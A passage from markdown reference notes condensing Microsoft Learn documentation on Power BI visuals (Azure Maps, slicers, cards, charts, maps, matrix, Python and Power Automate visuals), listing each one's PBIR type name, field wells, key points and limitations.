Source: https://learn.microsoft.com/en-us/azure/azure-maps/power-bi-visual-get-started (last updated 2026-11-26)

**visualType (PBIR):** `azureMap`

**Answers:** What fields does Azure Maps need? Which styles and layers can I use? What data goes to Azure?

**Use it for:** rich point and area maps with layers (bubble, 3D column, heat, filled, path, reference) and styles. Recommended map visual.
**Field wells:** Location; Latitude; Longitude; Legend; Size; Tooltips.
**Variants:** Styles: blank, grayscale light/dark, high contrast light/dark, night, road, road shaded relief, satellite, satellite road labels. Selection: circle, rectangle, polygon, travel time/distance.

## Key points
- Admin must enable the Azure Maps visual (Admin portal > Integration settings).
- Format > Map settings: Style, View (auto zoom or set zoom/center/heading/pitch), Controls (world wrap, style picker, navigation, selection, geocoding culture).
- Works in Desktop, service, mobile, Publish to web, embedding.
- Uses atlas.microsoft.com endpoints, which may need firewall access.
- Available everywhere except China (per this page).

## Limitations
- Not in export or subscriptions; not in "embed for your customers" create-report scenario.
- Up to 30,000 data points.
- Travel-time selection uses TomTom data, which may leave your geography.
~~~~~

### A.18 `references/learn/visuals/button-slicer.md`

~~~~~markdown
# Button slicer
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-button-slicer (last updated 2026-11-27)

**visualType (PBIR):** `advancedSlicerVisual` (its preview name was "advanced slicer")

**Answers:** How do I lay out buttons? How do I show a value under each button? How does Force selection work?

**Use it for:** filtering with styled buttons (images, labels, callouts).
**Field wells:** Field; Highlight label (measure shown under each button).
**Variants:** Layouts Vertical, Horizontal, Grid; Fixed size or Fit to space (formerly Autogrid).

## Key points
- Highlight label dims options with no related data.
- Conditional formatting on fill, callouts, borders, effects (Visual > Buttons > fx).
- Paste values (one per line); Show selected first.
- Single select and Force selection options.

## Limitations
- Sort by value only, not by label.
- With Force selection off, Ctrl-click still adds items under Single select; Force selection needs Single select.
- Filters that hide selected items don't clear those selections.
~~~~~

### A.19 `references/learn/visuals/buttons.md`

~~~~~markdown
# Buttons
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-buttons (last updated 2026-11-20)

**visualType (PBIR):** `actionButton`

**Answers:** How do I make a button that goes to another page? How do I add Apply all / Clear all slicer buttons? How do I give a button an image per state?

**Use it for:** app-like navigation and actions.
**Setup:** Insert > Buttons (Desktop) or Buttons in the service's edit mode. Format button > Button: Shape, Style (Apply settings to > State), Action (Type, Destination). Style > Fill for images per state.
**Variants:** Button types incl. Q&A, Apply all slicers, Clear all slicers. States: Default, On hover, On press, Disabled, Loading. Actions: Back, Bookmark, Drill through, Page navigation, Bookmark navigation, Q&A, Web URL, Apply all slicers, Clear all slicers, Data function.

## Key points
- Page navigation also works on shapes and images.
- Ctrl+click to test in edit mode.
- Tooltips can be conditionally formatted (hidden when equal to button text).
- Disabled state for drill-through; Loading for data-function buttons.
- Data function action needs the translytical task flow preview.
- For whole menus use [page-and-bookmark-navigators.md](page-and-bookmark-navigators.md).

## Limitations
- An action field can't take a numeric measure as its value.
~~~~~

### A.20 `references/learn/visuals/card.md`

~~~~~markdown
# Card (new card visual) and legacy cards
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-card (last updated 2026-11-29). The old "new card" URL (power-bi-visualization-new-card) now serves this same page. The multi-row card has no current article (its URL returns 404).

**visualType (PBIR):** `cardVisual` (new card); legacy `card` and `multiRowCard`

**Answers:** How do I show several KPIs in one card visual? How do I add a trend chart to a card? How do I show full numbers instead of K/M/bn? Is the new card the replacement for the legacy card?

**Use it for:** one or more headline metrics, optionally split by category, with reference labels, images and a trend chart. Microsoft recommends it for new reports.
**Field wells:** Values (each measure adds a card); Categories (a section per category value); Trend axis (preview; x-axis of the trend chart).
**Variants:** Card visual (GA; theme key `cardVisual` under `visualStyles`). Legacy single card and multi-row card can still be added via Visualizations … > Restore default visuals. Arrangements: Grid, Vertical, Horizontal; Fixed size or Fit to space.

## Key points
- Build visual > Card; each value adds a card. Existing legacy cards stay legacy.
- Cards > Layout arranges callout, image, reference labels and trend chart; order and backgrounds configurable.
- Trend chart (preview, November 2026): Line, Column, Bar or Shape map; no preview switch needed; tooltips and point selection cross-filter.
- Images: card image, callout image, category header background, from upload, URL (incl. OneLake) or a data column; Hover state can swap image.
- Category headers filter other visuals (Ctrl to add more).
- Display units default to Auto; set Callout values > Values > Display units = None for full numbers.
- Conditional formatting on font, background, border.
- Reports from Desktop before November 2025 are upgraded on publish.

## Limitations
- All values in one card share one Trend axis.
- Trend charts show ~100 points (sampled beyond that).
- Legacy cards don't support trend charts.
- Preview-era reports get new defaults (12px padding, reference labels at 50% of card). Parts of this section came from a summary of the page's long tail; check the source for details.
~~~~~

### A.21 `references/learn/visuals/column-bar-chart.md`

~~~~~markdown
# Column and bar charts
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-column-charts (last updated 2026-11-27). Learn has no separate bar-chart article; bars use the same settings, rotated.

**visualType (PBIR):** `columnChart` (stacked column), `clusteredColumnChart`, `hundredPercentStackedColumnChart`, `barChart` (stacked bar), `clusteredBarChart`, `hundredPercentStackedBarChart`

**Answers:** How do I build a column chart with a date hierarchy for drilling? How do I add a zoom slider? Which conditional formatting styles are available?

**Use it for:** comparing values across categories or periods (column for time, bar for long category names).
**Field wells:** X-axis (category or date); Y-axis (one or more measures); Legend (series field; not allowed with several Y measures); Small multiples; Tooltips.
**Variants:** Stacked, Clustered, 100% stacked (column and bar).

## Key points
- Minimum: one X field and one measure.
- A date hierarchy on X adds drill icons (drill up, drill-down mode, next level, expand all).
- Zoom slider: set X-axis type to Continuous, then turn on Zoom slider (X/Y, labels, tooltips).
- Interactions: Format > Edit interactions, then Filter / Highlight / None on other visuals.
- Conditional formatting: fx beside Columns > Color; styles Gradient, Rules, Field value (a measure returning a hex color).

## Limitations
- A categorical X-axis scrollbar starts at the left; use a continuous axis for dates.
- Intervals on continuous and secondary axes can't be set by hand.
- Axis-color conditional formatting applies to all categories; per-category colors need a series per category.
- Small multiples: no hierarchical axis (labels concatenate); titles lack display-unit/format options.
~~~~~

### A.22 `references/learn/visuals/combo-chart.md`

~~~~~markdown
# Combo chart (line and column)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-combo-chart (last updated 2026-11-27)

**visualType (PBIR):** `lineStackedColumnComboChart`, `lineClusteredColumnComboChart`

**Answers:** When is a combo chart better than two charts? How do I add a second Y-axis? How do I make both axes share one scale?

**Use it for:** a column and a line on one X-axis: measures with different ranges, correlation, or actual vs target.
**Field wells:** X-axis; Column y-axis; Line y-axis (can sit on a secondary axis); Tooltips.
**Variants:** Line and stacked column; Line and clustered column.

## Key points
- Build a column chart, sort the axis, then switch to a Line and … column icon.
- A measure in Line y-axis on its own creates a second axis with its own scale.
- Format: Y-axis and Secondary y-axis toggles, display units, title options.
- Shared scale: set secondary axis Min/Max to Auto and turn its Values off.
- Cross-filters and cross-highlights other visuals by default.

## Limitations
- The secondary axis shows/hides automatically by range overlap; its top-level toggle overrides that.
- Data labels may vanish at some sizes; resize.
- The shared-scale steps may need Values toggled off and on again.
~~~~~

### A.23 `references/learn/visuals/copilot-narrative.md`

~~~~~markdown
# Narrative visual with Copilot
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/copilot-create-narrative (last updated 2026-12-04)

**visualType (PBIR):** `aiNarratives` (same type for custom and Copilot modes)

**Answers:** How do I generate a summary of a report or chosen visuals with Copilot? How do I check where a sentence came from? Why is Copilot unavailable in my tenant?

**Use it for:** a Copilot-written summary of a report, pages or selected visuals, adjustable with prompts.
**Setup:** content dialog to include/exclude visuals and pages (optionally hidden bookmark visuals).
**Variants:** Copilot mode (default when available) and Custom mode ([smart-narrative.md](smart-narrative.md)); switching keeps the summary.

## Key points
- Add the Narrative visual → Copilot → Create → pick content → refine with prompts.
- Footnotes link to and highlight source visuals.
- Viewers can refresh the summary after changing filters.
- Supported in embedding (secure portal, SharePoint, org and customer embedding).
- The prompt is saved with the report.

## Limitations
- Admin must enable Copilot; capacity must be in a supported region; cross-region setting needed outside US/EU data boundary.
- Not on trial SKUs; service authors need paid dedicated Fabric capacity.
- Summary text can't be edited directly, only via prompts.
- Some visuals unsupported (e.g. key influencers). Personal bookmarks and hidden pages aren't included.
- Prompts capped at 10,000 characters.
~~~~~

### A.24 `references/learn/visuals/decomposition-tree.md`

~~~~~markdown
# Decomposition tree
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-decomposition-tree (last updated 2026-11-27)

**visualType (PBIR):** `decompositionTreeVisual`

**Answers:** How do I drill a measure by several dimensions in any order? How do I get the visual to suggest the next split? How do I lock levels for readers?

**Use it for:** ad hoc exploration and root-cause analysis.
**Field wells:** Analyze (measure); Explain by (dimensions); Tooltips.
**Variants:** AI splits: High value / Low value, Absolute or Relative analysis.

## Key points
- Click + on a node to pick the next dimension.
- Selecting a node in the last level cross-filters; selecting an earlier node changes the path.
- AI splits (light bulb) pick the dimension with the highest/lowest value; Relative compares against the rest of the column. Turn off under Analysis.
- Authors can lock levels; readers explore within and after them.

## Limitations
- Max 50 levels and 5,000 data points at once; top 10 per level shown.
- No on-premises Analysis Services.
- AI splits not supported with Azure AS, Report Server, Publish to web, or complex/extension measures in Analyze.
~~~~~

### A.25 `references/learn/visuals/filled-map.md`

~~~~~markdown
# Filled map (choropleth)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-filled-maps-choropleths (last updated 2026-11-27)

**visualType (PBIR):** `filledMap`

**Answers:** How do I shade regions by value? Why isn't my filled map rendering? Which firewall URLs does Bing need?

**Use it for:** how a value varies across regions (country, state, county…).
**Field wells:** Location (valid place names, required); Latitude; Longitude; Legend; Tooltips. Shading via conditional formatting, not a well.
**Variants:** Gradient shading (min/max, optional center color).

## Key points
- Select a geo field, then switch to Filled map.
- Fill colors > Colors > fx > Gradient, choose base field and colors.
- Selecting a region cross-filters the page; the Filters pane can exclude regions.
- Firewall must allow dev.virtualearth.net, platform.bing.com, www.bing.com/api/maps/mapcontrol.
- Microsoft recommends converting to Azure Maps.

## Limitations
- Invalid Location values → no map.
- Ambiguous names (e.g. Paris) need extra columns or lat/long.
- Bing deprecation scheduled, no date.
~~~~~

### A.26 `references/learn/visuals/funnel-chart.md`

~~~~~markdown
# Funnel chart
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-funnel-charts (last updated 2026-11-27)

**visualType (PBIR):** `funnel`

**Answers:** When does a funnel fit a process? What does each bar's tooltip show? How do I select several stages?

**Use it for:** sequential stages of a linear process (e.g. sales pipeline).  **Avoid when:** fewer than four stages, or the last stage is larger than the first.
**Field wells:** Category (stage); Values (count measure); Tooltips.
**Variants:** None listed.

## Key points
- First stage = intake, usually the largest.
- Hover shows stage value, % of first stage (overall conversion) and % of previous stage (drop rate).
- Selecting a bar cross-filters other visuals; Ctrl-click selects several.
- Sorting and small multiples are supported, per the page.

## Limitations
- None listed.
~~~~~

### A.27 `references/learn/visuals/gantt.md`

~~~~~markdown
# Gantt visual (preview)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-gantt (last updated 2026-11-17)

**visualType (PBIR):** `ganttChart`

**Answers:** How do I show task duration and progress? How do I show a milestone? How do I group tasks and format the date axis?

**Use it for:** project schedules: durations, progress, milestones, grouped tasks.
**Field wells:** Start and End (dates or measures); up to three category levels; Progress (measure); extra columns; Tooltips.
**Variants:** None listed. Status: preview.

## Key points
- Blank End = milestone (End can return blank for milestones, or equal Start).
- Progress styles: a translucent overlay or bordered bars with fill.
- Extra columns for owner, status, duration; Columns > Totals for subtotals.
- Colors cascade from Rows > Color; default transparency 70/80/90% for category levels and 100% for rows; finer control per category/row or conditional formatting.
- Date axis Auto-scale switches years/months/days; turn off to fix up to two levels. Weekend shading and a zoom axis are available.

## Limitations
- Up to 1,000 rows.
- With More granular, static colors may not apply to some levels; use conditional formatting.
- Auto-scale goes no finer than days.
- Measure formats may not show in tooltips/columns; use General > Data format.
~~~~~

### A.28 `references/learn/visuals/gauge.md`

~~~~~markdown
# Gauge (radial gauge)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-radial-gauge-charts (last updated 2026-11-27)

**visualType (PBIR):** `gauge`

**Answers:** How do I show progress toward a goal on a gauge? How do I add a target needle? How do I set fixed min and max?

**Use it for:** one value's progress toward a target, or its health.
**Field wells:** Value; Minimum value; Maximum value; Target value (needle); Tooltips.
**Variants:** None listed.

## Key points
- Defaults: min 0, max = double the current value.
- Min/Max/Target can come from measures (any aggregation) or be typed under Format > Gauge axis after removing the fields.

## Limitations
- None listed.
~~~~~

### A.29 `references/learn/visuals/goals-scorecards.md`

~~~~~markdown
# Goals and scorecards (service)
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/service-goals-create (last updated 2026-10-07)

**visualType (PBIR):** `scorecard` (the goals/metrics visual placed on a report page)

**Answers:** How do I create a scorecard with goals? How do I change tracking frequency? Who can create and share goals?

**Use it for:** tracking business goals in the Power BI service. A service feature, not a Desktop canvas visual.
**Setup:** goal form: Goal name (required), Owners, Current value, Final target, Status, Start date, Due date.
**Variants:** Manual goals; connected goals (values from report data; separate article service-goals-create-connected).

## Key points
- Scorecards (left nav) > New scorecard; rename and choose a workspace.
- New goal → fill fields → Save. Status from a preset or a status rule. Subgoals allowed.
- Tracking cycle defaults to daily; change per goal in See details > Time period.
- Share the scorecard; goal-level permissions control who sees or updates what.
- Each scorecard saves a related semantic model in the workspace.

## Limitations
- Prerequisites: Pro license (standard workspaces), Admin/Member/Contributor role, Build permission on the semantic model.
~~~~~

### A.30 `references/learn/visuals/image.md`

~~~~~markdown
# Image visual
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-image-visual (last updated 2026-11-27)

**visualType (PBIR):** `image`

**Answers:** How do I add a logo or photo? Where can the image come from? Can an image be clickable?

**Use it for:** static or data-bound images (logos, product photos).
**Setup:** Format > Image > Style > Image controls. Source: Upload image, Enter URL (web or OneLake file link), or Select from data. Plus Image fit, Shape (corner radius), Border, Background, Effects, Action.
**Variants:** None.

## Key points
- Fit modes: Fit, Fill, Center, Stretch.
- Per-state styling (Default, Hover, Pressed) with exposure, contrast, saturation, blur.
- Actions: page navigation, web URL.
- OneLake links authenticate as the viewer.
- Large images hurt performance.

## Limitations
- In the service, an uploaded image is labelled "Uploaded file" instead of its file name.
~~~~~

### A.31 `references/learn/visuals/input-slicer.md`

~~~~~markdown
# Input slicer (formerly text slicer)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-text-slicer (last updated 2026-11-27)

**visualType (PBIR):** `textSlicer` (its preview name was "text slicer")

**Answers:** How do I filter by typed text or numbers? Which operators exist? How do I collect input without a data column?

**Use it for:** typed or pasted filter values; collecting input for translytical task flows. GA (called text slicer in preview).
**Field wells:** Data column (filter mode). No column = input mode (no filtering).
**Variants:** Operators: Contains any (default), Contains all, Does not contain any, Starts with any, Does not start with any, Is any, Is not any.

## Key points
- Numbers: ranges (1-2), >2, <2, single values; each becomes a pill (double-click to edit, X to remove).
- Options: accept multiple values; numeric input only (task flows).
- Format: Apply button, input box, filter pills; icon size 0 hides buttons.

## Limitations
- Text and numeric columns only.
- Context-menu paste unavailable (Ctrl+V works in the box).
~~~~~

### A.32 `references/learn/visuals/key-influencers.md`

~~~~~markdown
# Key influencers
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-influencers (last updated 2026-11-27)

**visualType (PBIR):** `keyDriversVisual`

**Answers:** What factors drive low ratings or churn? Do influencers change when I filter? How do I see customer groups with high or low outcomes?

**Use it for:** ranking the factors that drive a metric; finding unusual segments.
**Field wells:** Analyze (metric); Explain by (candidate factors); Expand by (analysis level for measures/summarized fields).
**Variants:** Tabs Key influencers / Top segments; Categorical or Continuous analysis for numeric metrics.

## Key points
- Pick the target value in "What influences … to be"; left pane lists influencers, right pane details the selected one.
- Filters and slicers rerun the analysis.
- Format > Analysis: counts, sort, count type.
- Top segments: groups with high/low rates; bubble size = share of data.
- Uses a sample of 10,000 data points; ML.NET regression (influencers) and decision trees (segments), p-value 0.05.

## Limitations
- No DirectQuery, no live connection to Azure AS/SSAS, no Publish to web, no SharePoint Online embedding.
- Needs .NET Framework 4.6+.
- Categorical analysis unavailable when Discourage implicit measures is true (e.g. with calculation groups).
- Common errors: too few observations, too many categories (group values or use Continuous).
~~~~~

### A.33 `references/learn/visuals/kpi.md`

~~~~~markdown
# KPI
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-kpi (last updated 2026-11-27)

**visualType (PBIR):** `kpi`

**Answers:** How do I show a KPI with a trend and a goal? Why is my KPI out of order?

**Use it for:** progress toward a goal, and how far ahead or behind.
**Field wells:** Value (indicator); Trend axis (continuous field, usually month); Target (goal measure).
**Variants:** None listed.

## Key points
- Build a line-style chart (measure on Y, time on X), sort ascending, then switch to KPI. You can't sort after converting.
- Format: Callout value, Icons, Trend axis (Direction e.g. High is good), Target label (distance-to-goal style), Date.
- Goals must exist in the model (or an imported sheet of goals).
- Works on mobile.

## Limitations
- No trend axis if the axis column isn't continuous or contains nulls.
~~~~~

### A.34 `references/learn/visuals/line-chart.md`

~~~~~markdown
# Line chart
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-line-chart (last updated 2026-11-27)

**visualType (PBIR):** `lineChart` (area variants: `areaChart`, `stackedAreaChart`, `hundredPercentStackedAreaChart`)

**Answers:** Several lines: measures or a legend field? When do I use the secondary Y-axis? How do I add forecasting or anomaly detection?

**Use it for:** trends over time.
**Field wells:** X-axis (one or more fields → hierarchy); Y-axis (measures = static series); Secondary Y-axis; Legend (one field = dynamic series); Small multiples; Tooltips.
**Variants:** Line, Area, Stacked area, 100% stacked area; lines also appear in combo charts.

## Key points
- Several X fields add drill icons.
- Lines card: color, width, style (solid/dashed/dotted/custom), interpolation (straight/smooth/step).
- Markers, data labels, and series labels (name at line end, optional leader lines).
- Axis options: categorical/continuous, range, log scale, invert, titles.
- Small multiples share the Y-axis by default; turn off Shared y-axis and use Scale to fit for independent scales.
- Anomaly detection and forecast need a single series and a continuous X-axis (see [anomaly-detection.md](anomaly-detection.md)).

## Limitations
- Several Y measures → no Legend.
- Segment formatting (color, shaded area) only with a single series.
- Gaps: categorical axes break when "Show items with no data" is on; continuous axes connect across gaps.
- Area variants differ in analytics support.
~~~~~

### A.35 `references/learn/visuals/list-slicer.md`

~~~~~markdown
# List slicer
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-list-slicer (last updated 2026-11-17)

**visualType (PBIR):** `listSlicer`

**Answers:** How do I use dropdown mode with search and pills? How do I build a hierarchy list slicer? What is Restrict to leaf nodes?

**Use it for:** long or hierarchical lists with images, labels, search, dropdown.
**Field wells:** Values (add fields top-down for a hierarchy).
**Variants:** List (vertical, horizontal, grid); Dropdown mode; Fixed size / Fit to space.

## Key points
- Dropdown keeps item formatting; selections show as pills (+count pill); turn off Single line to wrap pills.
- Select all then clearing items shows "Not (item)" pills.
- Restrict to leaf nodes: only lowest level selectable (turning on clears selections).
- Search, eraser, conditional formatting, paste supported.

## Limitations
- Sort by value only; same Single select / Force selection rules as the Button slicer; hidden selected items stay selected.
~~~~~

### A.36 `references/learn/visuals/map-bubble.md`

~~~~~markdown
# Map (bubble map, Bing) – tips
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-map-tips-and-tricks (last updated 2026-11-27). Learn's page for this visual is a tips article, not a full reference.

**visualType (PBIR):** `map`

**Answers:** How do I make my map geocode correctly? Lat/long or a location field? What data is sent to Bing?

**Use it for:** bubbles sized by a measure at locations.  **Avoid when:** starting new work; Microsoft recommends Azure Maps.
**Field wells:** Location; Latitude; Longitude (decimal numbers); Size; Legend; Tooltips.
**Variants:** Bubble, scatter, dot plot maps; geo-hierarchy drill modes.

## Key points
- Bing geocodes Location values (a best guess). With lat/long, no data goes to Bing.
- In Desktop, set Data category (Address, City, Postal Code, State, Country/Region, Place…).
- One location type per column; add more geo columns (e.g. state) to disambiguate.
- Without lat/long, data aggregates at Location level.
- Several fields in Location give drill-down.
- Azure Maps is GA (except sovereign clouds) and existing maps can be converted.

## Limitations
- Bing Maps visuals are slated for deprecation.
- Ambiguous names geocode wrongly without context.
~~~~~

### A.37 `references/learn/visuals/maps-overview.md`

~~~~~markdown
# Map visuals overview (which map to use)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-map-visualizations-overview (last updated 2026-11-27)

**visualType (PBIR):** Azure Maps `azureMap` · Shape map `shapeMap` · Map `map` · Filled map `filledMap` · ArcGIS: not listed in Microsoft's schemas

**Answers:** Which built-in map should I use? Which maps are being deprecated in favor of Azure Maps?

| Map | Best for | Status | Note |
|---|---|---|---|
| [Azure Maps](azure-maps.md) | Bubble, 3D column, heat, filled, marker, path and reference layers; pie overlays; clustering | Recommended; admin must enable it (Admin portal > Integration settings) | Upgrade target for Bing maps |
| [Shape map](shape-map.md) | Coloring regions, incl. custom TopoJSON/GeoJSON (floor plans, territories) | Preview (per overview) | Built-in, uploaded or URL maps |
| [Map (Bing)](map-bubble.md) | Bubbles sized by a measure; geocodes addresses, cities, lat/long | Bing visual scheduled for deprecation, no date | Existing reports keep working |
| [Filled map (Bing)](filled-map.md) | Shading regions by value (choropleth) | Same Bing deprecation | |
| [ArcGIS](arcgis-maps.md) | Spatial analysis, demographics, reference layers, drive-time | Esri product; features vary by license | |

- All support cross-filtering, tooltips, zoom/pan, and automatic geo field categorization.
- Move to Azure Maps unless users are in China, Korea, or government/sovereign clouds (where it isn't available).
~~~~~

### A.38 `references/learn/visuals/matrix.md`

~~~~~markdown
# Matrix
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-matrix-visual (last updated 2026-11-27)

**visualType (PBIR):** `pivotTable`

**Answers:** How do I show a hierarchy across rows and columns? How do I expand all levels on load? How do I keep row headers visible while scrolling?

**Use it for:** pivot-table analysis across several dimensions with drill-down.
**Field wells:** Rows (hierarchy, outermost first); Columns (hierarchy); Values (measures).
**Variants:** None listed.

## Key points
- Expand/collapse with +/- on headers; **Auto expand** under Row headers / Column headers > Options shows all levels on load.
- In Explore, added rows and columns auto-expand by default.
- Row headers frozen by default (Layout > Freeze); viewers can toggle per session.
- Embedding: `autoExpand` on rowHeaders/columnHeaders via the Authoring SDK.
- Column widths, custom totals, conditional formatting and Filter action work as on the table, plus finer widths for column hierarchies.

## Limitations
- Custom totals: not in Explore; numeric only; field formatting not carried over.
- Auto-size reads first 20 columns and 50 rows.
- Mobile width is separate; width 0 hides a column on mobile only.
~~~~~

### A.39 `references/learn/visuals/numeric-range-slicer.md`

~~~~~markdown
# Numeric (and date) range slicer
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-slicer-numeric-range (last updated 2026-11-20). The old /visuals/desktop-slicer-numeric-range URL returns 404.

**visualType (PBIR):** `slicer` (range is a style set in the slicer's options)

**Answers:** How do I filter a number column by range? What are Between / ≤ / ≥ modes? Does it work with measures?

**Use it for:** range filters on numeric or date columns.  **Avoid when:** you need to filter by a measure (unsupported).
**Field wells:** Field (numeric or date column).
**Variants:** Between (default), Less than or equal to, Greater than or equal to.

## Key points
- Slicer visual + numeric field; mode under Format > Visual > Slicer settings > Options.
- Slider or typed values; whole-number fields snap to integers.
- Date ranges show Short Date per locale; typed values may fall outside the data.

## Limitations
- Filters underlying rows, not aggregates; no measures.
~~~~~

### A.40 `references/learn/visuals/page-and-bookmark-navigators.md`

~~~~~markdown
# Page and bookmark navigators
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/button-navigators (last updated 2026-11-20)

**visualType (PBIR):** `pageNavigator`, `bookmarkNavigator`

**Answers:** How do I add a page or bookmark navigator? How do they stay in sync with pages/bookmarks? How do I show only some bookmarks or allow deselection?

**Use it for:** navigation menus without wiring individual buttons.
**Setup:** Insert > Buttons > Navigator > Page navigator / Bookmark navigator (service: Edit > Buttons > Navigator). Bookmarks must exist first. Format navigator > Pages/Bookmarks tab.
**Variants:** Page navigator; Bookmark navigator. Grid layout: Horizontal, Vertical, Grid; separate Selected state formatting.

## Key points
- Page navigator mirrors page names and order and updates automatically; hidden and tooltip pages can be shown or hidden.
- Ctrl+click to use buttons in edit mode.
- Bookmark navigator mirrors a bookmark group (default: all bookmarks).
- Allow deselection + "Launch on deselection" bookmark.
- Same formatting as buttons (fill, text, outline, shape, shadow, glow, rotation).
- A button destination driven by conditional formatting from a single-select slicer of page names gives slicer-based navigation (exact name match).
- Accessibility: alt text, place near affected visuals, clear labels.

## Limitations
- Several bookmark navigators with overlapping bookmark settings may highlight the wrong button.
- Selected state isn't reflected in exports.
~~~~~

### A.41 `references/learn/visuals/paginated-report-visual.md`

~~~~~markdown
# Paginated report visual
Source: https://learn.microsoft.com/en-us/power-bi/visuals/paginated-report-visual (last updated 2026-11-27)

**visualType (PBIR):** `rdlVisual`

**Answers:** How do I embed a paginated report in a Power BI report? How do I pass filters to its parameters? What can users export?

**Use it for:** a paginated report beside other visuals, for big exports, detail and documents.  **Avoid when:** it's the only thing on the page, or migrating on-prem content; use the paginated report directly.
**Setup:** Visualizations > Paginated report > Connect to report (one saved in the service) > Set parameters (drag fields into Parameters or keep defaults). Format: Toolbar, Parameters, Auto-apply filters.
**Variants:** None.

## Key points
- Workspace must be on Premium or Fabric F64+; keep report and paginated report in the same workspace or it won't render.
- Mapped fields cross-filter it; Auto-apply filters is off by default.
- Toolbar export: Excel, PDF, Accessible PDF, CSV, PowerPoint, Word, MHTML, XML. Excel up to 1,000,000 rows (vs 150,000 for normal Export data).
- Embedding for customers: service principal + multi-resource embed token.
- In apps, include the paginated report and subreports; viewers need Viewer on its workspace.

## Limitations
- Not supported in subscriptions or report export.
- 30,000-value limit on passed values (extra rows dropped, results may be wrong).
- Session ends with the access token; no automatic refresh.
- Deployment pipelines don't rebind it.
- Check whether mapped fields are summarized; date parameter mismatches have three workarounds on the page.
~~~~~

### A.42 `references/learn/visuals/pie-donut-chart.md`

~~~~~markdown
# Pie and donut charts
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-pie-donut-chart (last updated 2026-11-27)

**visualType (PBIR):** `pieChart`, `donutChart`

**Answers:** How do I show parts of a whole? How do I put a total in the middle of a donut? How do I drill into slices?

**Use it for:** each category's share of a total.  **Avoid when:** many slices; the page advises about 3–6.
**Field wells:** Legend (category; add a second level to drill); Values (measure); Tooltips.
**Variants:** Pie; Donut (hollow center).

## Key points
- Donut only: **Center value** toggle shows the total; format number, units, font, label, image, background, or a custom measure.
- The center value follows filters, cross-highlighting, drilling and slice selection.
- A Legend hierarchy adds drill icons.
- Interactions via Format > Edit interactions.

## Limitations
- Center value: donut only, fixed in the middle, hidden when empty or too small.
- Conditional formatting isn't officially supported.
- No hard cap on slices, but readability and performance drop as the count rises.
~~~~~

### A.43 `references/learn/visuals/power-apps-visual.md`

~~~~~markdown
# Power Apps visual
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-powerapp (last updated 2026-11-27)

**visualType (PBIR):** not listed in Microsoft's PBIR or theme schemas

**Answers:** How do I embed a Power App in a report? Does it follow report filters? How do I create the app from the visual?

**Use it for:** an embedded Power App that uses report data (e.g. write-back).
**Setup:** Power Apps icon → add fields → choose environment → Create new (opens Power Apps Studio with live data) or pick an existing app → save.
**Variants:** None.

## Key points
- Desktop and service (edit mode).
- Needs Power BI and Power Apps subscriptions.
- Starter app is a gallery of the chosen fields.
- Report slicers and filters update the app's data.
- Chrome or Edge recommended.

## Limitations
- See the Power Apps troubleshooting article linked on the page.
~~~~~

### A.44 `references/learn/visuals/power-automate-visual.md`

~~~~~markdown
# Power Automate visual
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/power-bi-automate-visual (last updated 2026-11-20)

**visualType (PBIR):** not listed in Microsoft's PBIR or theme schemas

**Answers:** How do I let users run a flow from a report button? How do I pass filter values to the flow? Who can run it?

**Use it for:** a button that runs a cloud flow using the report's current data.  **Avoid when:** Publish to web, embedded analytics, export, or GCC/GCC High tenants.
**Setup:** Power Automate icon (Desktop: also Insert > Power Platform) → add fields to Power Automate data → … > Edit → pick or create a flow (New > Instant cloud flow) → Apply. Format button text, font, fill.
**Variants:** None.

## Key points
- Flows run only from the report, not from the Power Automate portal; create them from the button so the trigger sees the fields.
- Ctrl+click to test; run history under More commands > Details.
- Fields reach the flow only if referenced.
- Share via Run only users, or co-owners.
- Data is processed in the flow's geography.
- Not listed on the visualizations overview page.

## Limitations
- No extra manual inputs; max 1,000 records; runner needs flow permission.
~~~~~

### A.45 `references/learn/visuals/python-visual.md`

~~~~~markdown
# Python visual (retiring May 2027)
Source: https://learn.microsoft.com/en-us/power-bi/connect-data/desktop-python-visuals (last updated 2026-11-09)

**visualType (PBIR):** `pythonVisual`

**Answers:** How do I add a Python visual? Do they work in the service? When do they stop working?

**Use it for:** custom plots with pandas/Matplotlib.  **Avoid when:** building anything new: retires May 2027 (stops rendering in published reports).
**Setup:** Python visual > Enable; fields to Values arrive as dataframe `dataset` (e.g. `dataset["Age"]`); not summarized by default; write code, Run.
**Variants:** None.

## Key points
- Install Python plus pandas and Matplotlib; enable Python scripting.
- Duplicate rows are grouped; add an index field to keep all rows.
- Redraws on run, refresh, filter, highlight.
- Service: Pro/PPU or Premium workspace; Fabric regions only.
- Security prompt on first view.

## Limitations
- 150,000 rows / 250 MB input; strings over 32,766 characters truncated; 72 DPI; 5-minute timeout.
- Not interactive; no cross-filtering out; default display device only.
- Fields from unrelated tables cause an error; no column renaming.
~~~~~

### A.46 `references/learn/visuals/q-and-a.md`

~~~~~markdown
# Q&A visual (being retired)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-q-and-a (last updated 2026-11-27)

